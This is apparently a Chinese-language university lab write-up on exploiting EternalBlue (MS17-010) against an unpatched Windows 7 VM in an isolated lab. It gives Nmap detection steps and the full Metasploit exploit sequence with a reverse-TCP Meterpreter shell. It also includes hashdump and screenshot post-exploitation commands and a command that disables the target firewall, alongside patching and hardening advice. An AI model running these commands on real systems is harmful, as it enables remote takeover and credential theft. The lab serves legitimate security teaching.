# Lab 10 — EternalBlue (MS17-010)

> 课程实验 10 · SMB 远程代码执行
> 环境：Kali Linux 2026.3 虚拟机（攻击机）+ Windows 7 SP1 x64 虚拟机（靶机），VMware NAT 隔离子网。

## 实验目标

1. 理解 MS17-010（CVE-2017-0144，永恒之蓝）的成因与危害，掌握 SMBv1 与 445 端口在攻击链中的作用；
2. 掌握用 Nmap 对 SMB 服务进行端口探测与漏洞验证；
3. 掌握 Metasploit `ms17_010_eternalblue` 模块的配置与利用流程；
4. 熟悉 Meterpreter 会话中的基本后渗透操作（`sysinfo`、`getuid`、`hashdump`、`screenshot`、`shell`）；
5. 理解补丁管理、禁用 SMBv1、端口收敛等防御措施。

## 实验环境

| 角色 | 操作系统 | IP | 工具/服务 |
|------|----------|----|-----------|
| 攻击机 | Kali Linux 2026.3 | `192.168.141.137` | Nmap、Metasploit Framework |
| 靶机 | Windows 7 SP1 x64 旗舰版（未安装 MS17-010 补丁） | `192.168.141.138` | 系统自带 SMB 服务（445） |

网络拓扑：

```text
Kali VM (192.168.141.137)
        │
   VMware NAT (VMnet8, 192.168.141.0/24)
        │
Windows 7 VM (192.168.141.138)
```

> 两台主机均为本人搭建的隔离虚拟机，靶机由官方原版 Windows 7 SP1 镜像全新安装，未执行 Windows Update，关闭防火墙，仅用于本实验。靶机不包含真实个人数据，也不接入生产网络。

## 漏洞原理

永恒之蓝是 Windows SMBv1 协议实现中的远程代码执行漏洞，位于内核驱动 `srv.sys` 处理 SMBv1 `Trans2` 二次请求的路径：

1. 正常流程中，客户端告知服务端数据缓冲区大小，服务端据此分配并拷贝内存；
2. 攻击者在一个数据包中谎报实际数据量（声称很小、实际发送很大）；
3. `srv.sys` 缺乏严格的边界检查，把过量数据拷贝进尺寸不足的内核缓冲区，造成内核级缓冲区溢出；
4. 攻击者通过多次发送特定大小的 SMB 数据包“塑造”内核内存池布局，使溢出数据覆盖可预测的函数指针或返回地址；
5. 执行流被引导至精心构造的 Shellcode，以内核态（Ring0）最高权限部署载荷。

SMB 服务默认监听 445 端口，因此 445 开放是探测与利用该漏洞的前提。

## 实验步骤

### 1. 环境与连通性

```bash
# 靶机（Windows 7）
ipconfig
netsh advfirewall set allprofiles state off
netsh advfirewall show allprofiles state

# 攻击机（Kali）
ip -4 addr show
ping -c 4 192.168.141.138
```

### 2. 漏洞探测

```bash
# 确认 139/445 端口与服务版本
nmap -Pn -p 139,445 -sV 192.168.141.138

# 用 NSE 脚本验证 MS17-010
nmap -p 445 --script smb-vuln-ms17-010 192.168.141.138
```

预期：445 开放，NSE 输出 `VULNERABLE`。

### 3. Metasploit 验证与利用

```text
msfconsole -q

use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 192.168.141.138
run
# 预期：Host is likely VULNERABLE to MS17-010!

use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.141.138
set LHOST 192.168.141.137
set payload windows/x64/meterpreter/reverse_tcp
show options
exploit
```

### 4. Meterpreter 后渗透

```text
sysinfo
getuid
hashdump
screenshot
shell
```

## 实验结果

- Nmap 确认 445 端口开放，`smb-vuln-ms17-010` 输出 `VULNERABLE`；
- MSF auxiliary 扫描确认目标缺少 MS17-010 补丁：

  ```text
  [+] 192.168.141.138:445 - Host is likely VULNERABLE to MS17-010!
      - Windows 7 Ultimate 7601 Service Pack 1 x64 (64-bit)
  ```

- `exploit/windows/smb/ms17_010_eternalblue` 成功建立 Meterpreter 会话；
- `sysinfo` 显示靶机为 Windows 7 SP1 x64，`getuid` 显示 `NT AUTHORITY\SYSTEM`；
- `hashdump` 可导出本地账户哈希，`screenshot` 可截取靶机桌面，`shell` 可进入 `cmd`。

> 公开仓库中的 `msf_config.txt` 已将 LM/NT 哈希值替换为 `<LM-hash>:<NT-hash>` 占位符，避免凭据信息被直接复制传播；靶机为一次性实验虚拟机，相关账户使用空口令。

## 关键文件

| 文件 | 说明 |
|------|------|
| [`code/lab10_commands.sh`](code/lab10_commands.sh) | 按阶段整理的操作命令脚本，逐条注释参数含义 |
| [`code/msf_config.txt`](code/msf_config.txt) | MSF 模块实际配置、`show options` 输出、exploit 与后渗透结果记录 |
| [`code/PACKAGE-README.txt`](code/PACKAGE-README.txt) | 原始代码包说明 |
| [`docs/实验10-永恒之蓝漏洞利用实验（msf）.docx`](docs/实验10-永恒之蓝漏洞利用实验（msf）.docx) | 课程实验要求 |

## 常见问题

| 现象 | 原因 | 处理 |
|------|------|------|
| exploit 失败 | 靶机防火墙未关、已打补丁、两台主机不在同一网段、`RHOSTS`/`LHOST` 填错 | 逐项核对 `show options`，先 `ping` 再扫描 |
| 靶机蓝屏/重启 | 内核态利用本身不稳定 | 重启靶机后重试，属于常见现象 |
| `smb_ms17_010` 有 recog 正则告警 | Metasploit 自带第三方库提示 | 不影响检测结果 |
| 445 不通 | 防火墙、SMB 服务未启动、网络模式不对 | 检查 `netsh`、`services.msc`、VMware 网络 |

## 防御与思考

1. **及时打补丁**：安装 MS17-010（KB4013389）及后续累积更新；
2. **禁用 SMBv1**：通过“启用或关闭 Windows 功能”或 PowerShell `Disable-WindowsOptionalFeature -Online -FeatureName SMB1Protocol`；
3. **限制 445 暴露面**：边界防火墙禁止 445 入站，内网分段，禁止跨区 SMB；
4. **主机防护**：开启防火墙、开启 SMB 签名、最小权限运行服务；
5. **检测与审计**：部署 IDS/IPS 规则，监控异常 SMB `Trans2` 请求、Meterpreter 回连、哈希导出行为；
6. **备份与恢复**：定期备份，演练勒索软件场景。

## 安全与合规

本实验的全部操作仅限本人自建的隔离虚拟机环境，未扫描、攻击任何未授权的第三方设备或网络系统。永恒之蓝曾被用于 WannaCry 等大规模勒索攻击，利用该漏洞对未授权系统进行操作可能构成违法犯罪。请遵守《中华人民共和国网络安全法》《中华人民共和国刑法》等法律法规。
